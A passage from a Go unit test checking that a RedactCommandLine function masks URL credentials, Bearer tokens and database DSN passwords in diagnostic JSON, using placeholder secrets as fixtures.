    "2026-12-01T10:00:01Z INFO Connecting to https://user:pass@server.example.com:8443",
    "2026-12-01T10:00:02Z INFO Auth header: Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.dummy"
  ]
}`

	redacted, changed := RedactCommandLine(diagJSON)
	if !changed {
		t.Fatal("expected diagnostic bundle JSON to be redacted")
	}

	// Check that secrets are redacted
	if strings.Contains(redacted, "user:pass@") {
		t.Errorf("URL credentials not redacted: %s", redacted)
	}
	// The JWT inside Bearer token is redacted as part of the Bearer token
	if !strings.Contains(redacted, "[REDACTED:bearer:") {
		t.Errorf("expected Bearer redaction marker: %s", redacted)
	}
	if !strings.Contains(redacted, "[REDACTED:url_cred:") {
		t.Errorf("expected URL cred redaction marker: %s", redacted)
	}

	// Test DSN redaction
	dsnJSON := `{"db_dsn": "postgres://user:password@localhost:5432/ruru?sslmode=disable"}`
	redactedDSN, changedDSN := RedactCommandLine(dsnJSON)
	if !changedDSN {
		t.Fatal("expected DSN to be redacted")
	}
	if strings.Contains(redactedDSN, "password") {
		t.Errorf("DSN password not redacted: %s", redactedDSN)
	}
	if !strings.Contains(redactedDSN, "[REDACTED:") {
		t.Errorf("expected redaction marker in DSN: %s", redactedDSN)
	}

	// Test email redaction (if implemented)
	emailJSON := `{"contact_email": "admin@example.com"}`
	redactedEmail, changedEmail := RedactCommandLine(emailJSON)
	// Note: emails are not currently redacted by RedactCommandLine
	// This test documents the current behavior
	_ = redactedEmail
	_ = changedEmail
}
